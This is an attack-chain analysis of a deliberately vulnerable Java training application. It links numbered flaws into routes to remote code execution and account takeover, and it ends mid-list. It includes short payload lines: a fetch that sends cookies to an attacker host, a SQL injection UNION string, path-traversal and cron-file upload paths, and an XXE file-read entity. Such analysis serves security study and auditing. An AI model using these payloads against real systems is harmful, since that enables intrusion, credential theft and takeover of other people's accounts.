# Vulnerability Chains — java_seccode

## Chain 1 — Unauthenticated RCE via exposed RMI registry + gadget-rich classpath
**Vulns used:** 1 → (9/10, 22, 23, 46 as gadget sources)
**Impact: Unauthenticated, network-reachable RCE (no HTTP auth layer involved at all)**

Steps:
1. **[1]** RMI registry is bound on all interfaces with no auth — attacker connects directly from any network position.
2. **[gadget libs]** The application ships exploitable deserialization gadget chains on its classpath (confirmed by the working Fastjson TemplatesImpl gadget [10], Groovy [23], XStream [46], YAML [22] endpoints — these libraries are present and loaded).
3. Attacker sends a ysoserial-style serialized payload to the RMI registry/JRMP endpoint; the JVM deserializes it and the gadget chain executes.

Mechanism: classic RMI endpoint deserialization attack (`ysoserial JRMPClient`/registry attack). The registry deserializes untrusted streams, and the presence of known gadget libraries (Fastjson, Groovy, Commons*, etc.) supplies the chain.
**Precondition:** network access to the RMI port; a workable gadget for the exact library versions on the classpath.

---

## Chain 2 — SQL injection → plaintext credential dump → authenticated RCE
**Vulns used:** 24 (or 25–28) → 29 → 60 (alternative entry) → 9/17/19/37/38/46
**Impact: Unauthenticated → full server RCE**

Steps:
1. **[24/25/26/27/28]** Any SQLi endpoint (e.g., string-concatenation JDBC Statement) → extract the users table.
2. **[29]** Passwords are stored/returned in **plaintext** in logs and HTTP responses — no cracking needed; the dump directly yields valid logins.
3. Authenticate with dumped credentials and hit any of the authenticated RCE endpoints (Fastjson [9], QLExpress [17], SpEL [38/39], SSTI [37], command injection [19/20], XStream [46]).
4. **[60]** Shortcut: hardcoded credentials in `WebSecurityConfig` make step 1–2 optional if the app is unmodified — known creds → straight to the RCE endpoints.

Mechanism: SQLi (`' UNION SELECT password FROM users--`) → response/log leaks plaintext password → session established → RCE payload to e.g. the Fastjson endpoint.
**Precondition:** RCE endpoints sit behind authentication (default in this app's security config).

---

## Chain 3 — Arbitrary file read → JWT secret disclosure → forged tokens → full account takeover
**Vulns used:** 16 (or 30/32 via `file://`, or 52 XXE echo) → JWT forgery
**Impact: Complete authentication bypass / account takeover of any user incl. admin**

Steps:
1. **[16]** Path traversal (`../../etc/...`) reads arbitrary files; equivalently **[30/32]** SSRF with `file://` protocol, or **[52]** in-band XXE echo, all give the same primitive: arbitrary file read.
2. Read the application configuration (e.g., `application.properties`/`application.yml` inside or next to the jar) to obtain the JWT signing secret.
3. Forge a JWT for any user (admin) with the leaked key, set it as the cookie, and access any authenticated endpoint — including the RCE endpoints from Chain 2 step 3.

Mechanism: `GET /path_traversal_vuln?filename=../../../../app/application.yml` → extract `jwt.secret` → `jjwt`-sign `{"sub":"admin"}` → cookie replay.
**Precondition:** signing secret stored in a file readable by the app process (typical for this codebase).

---

## Chain 4 — XSS → HttpOnly-less JWT theft → account takeover
**Vulns used:** 44 or 45 → 14
**Impact: Session/account takeover of victims**

Steps:
1. **[44]** Reflected XSS: craft a link; or **[45]** stored XSS via attacker-controlled cookie value for persistent payload delivery.
2. **[14]** The JWT cookie lacks `HttpOnly`, so `document.cookie` exposes the token.
3. Exfiltrate the JWT to the attacker; replay it from anywhere (JWT bearer cookie) → full impersonation of the victim, including access to authenticated RCE endpoints.

Mechanism: `<script>fetch('//attacker/'+document.cookie)</script>` in the vulnerable echo parameter.
**Precondition:** victim must be logged in and trigger the payload (reflected) or load any page while the malicious cookie is set (stored).

---

## Chain 5 — Credential-reflecting CORS + CSRF disabled → full account compromise from attacker page
**Vulns used:** 4 (or 5) → 62
**Impact: Read AND write access to the victim's account via a single drive-by visit**

Steps:
1. **[4]** Server reflects any attacker `Origin` with `Access-Control-Allow-Credentials: true` — attacker's page may read authenticated responses cross-origin. **[5]** The bare-domain `@CrossOrigin` + first-level-subdomain matching is an alternative entry (e.g., `evil-joychou.com` or subdomain takeover of a whitelisted sub).
2. **[62]** CSRF protection is disabled, so the same attacker page can additionally issue **state-changing** authenticated POSTs (which CORS alone would block at the preflight/simple-request level for complex payloads).
3. Combined: the attacker page reads victim data (token/IDs via CORS) and performs arbitrary actions (password change, data modification via no-CSRF-check endpoints).

Mechanism: `fetch('https://victim/xxx', {credentials:'include'})` with `Origin: https://evil.com` — response readable; POST requests accepted without CSRF token.
**Precondition:** victim logged in and visiting attacker-controlled content.

---

## Chain 6 — Arbitrary file write → code execution outside the app
**Vulns used:** 11 or 12 → (16 optionally for recon)
**Impact: RCE / persistence on the host, beyond the app's own context**

Steps:
1. **[11]** `getOriginalFilename()` traversal, or **[12]** the upload endpoint that bypasses all three validation checks, writes attacker-controlled content to an arbitrary path.
2. **[16]** (optional recon) file read to locate writable-and-executed targets: cron dirs (`/etc/cron.d/`), `~/.ssh/authorized_keys`, systemd units, or overwrite the app's own config to inject deserialization-friendly settings.
3. Write the payload; the OS/scheduler/SSH consumes it → command execution as the service user.

Mechanism: multipart upload with filename `../../../../etc/cron.d/pwn` containing a cron line.
**Precondition:** the service user has write permission on the target path (very likely for its own home/config dirs).

---

## Chain 7 — XXE → credential/secret disclosure → authenticated RCE
**Vulns used:** 52 (best: in-band echo) or 47–51/54–59 (blind, needs OOB exfil) → 60/config → RCE endpoints
**Impact: Unauthenticated → account access → RCE**

Steps:
1. **[52]** XXE with response echo: `<!ENTITY xxe SYSTEM "file:///app/config/...">` returns file contents directly in the HTTP response (no OOB needed). The OOXML/XLSX variants [57/59] give the same read via an uploaded spreadsheet.
2. Extract hardcoded credentials [60] or the JWT secret (merges into Chain 3).
3. Authenticate → reach RCE endpoints (as Chain 2).

**Precondition:** XML endpoints reachable; for blind variants, outbound connectivity from the server for OOB exfil.

---

## Chain 8 — Deserialization blacklist bypass (mitigation defeat)
**Vulns used:** 8 → 6
**Impact: RCE on an endpoint that is nominally "patched"**

Steps:
1. **[6]** Native Java deserialization of the attacker-controlled cookie.
2. **[8]** The only guard is a class **blacklist** and it only catches `InvalidClassException` — any gadget class not on the blacklist passes, and other exception types (e.g., during gadget init) may abort the check inconsistently.
3. Use a non-blacklisted gadget available on the classpath (Groovy, Fastjson-dependent, JNDI-based gadgets, etc.) → RCE despite the mitigation.

**Precondition:** knowledge of the blacklist contents (source is in the repo) and a matching gadget in the dependency tree.

---

## Chain 9 — QLExpress sandbox blacklist bypass
**Vulns used:** 18 → 17
**Impact: RCE on the "hardened" expression endpoint**

Steps:
1. **[17]** User input is evaluated by QLExpress.
2. **[18]** The sandbox is blacklist-only; blacklist entries are bypassable (reflection wrappers, alternate class-loading syntax, string construction tricks).
3. Bypassed sandbox → `Runtime.exec` equivalent → RCE.

**Precondition:** none beyond endpoint access (auth as applicable).

---

## Chain 10 — DNS rebinding → SSRF filter bypass → internal service access
**Vulns used:** 36 → 31/33/34/35
**Impact: Access to internal-only services from outside**

Steps:
1. **[36]** The SSRF validation resolves the hostname, then the HTTP client re-resolves at request time (TOCTOU) — rebind DNS so the check sees a safe IP but the connection goes to `127.0.0.1`/internal RFC1918.
2. **[31/34/35]** Use any no-validation client (RestTemplate, HttpUtil, HttpAsyncClient) to reach internal services: Spring Boot actuators, the local RMI registry [1], admin panels.
3. If an exploitable internal service is found (e.g., actuator + env/post restart tricks, or RMI per Chain 1), escalate to code execution; in cloud environments, hit the metadata service for instance credentials.

**Precondition:** attacker-controlled authoritative DNS; internal service worth reaching.

---

## Possible but weaker chain
- **43 (server-side forward) → auth bypass:** a forward to a protected path may skip re-evaluation of the security filter chain depending on dispatcher configuration — could reach authenticated endpoints unauthenticated. Verify empirically; if forwards re-enter the filter chain, this is an auth bypass primitive, otherwise standalone.

## Standalone (no meaningful chaining beyond their own impact)
- **15** Log4Shell — self-sufficient pre-auth RCE.
- **19, 20, 21, 22, 23, 37, 38, 39, 46, 7, 9** — each is already direct RCE; chaining adds nothing.
- **24–28** — SQLi is fully exploitable alone (Chain 2 is its escalation, not a requirement).
- **40, 41, 42** — open redirects: phishing only; no OAuth/token flow in this app to amplify.
- **13** — race-condition file deletion: DoS/integrity issue; no reliable escalation.
- **58** — zip bomb DoS.
- **61** — auth bypass on `/black_path` is impactful alone; nothing else in the list depends on that specific path.
- **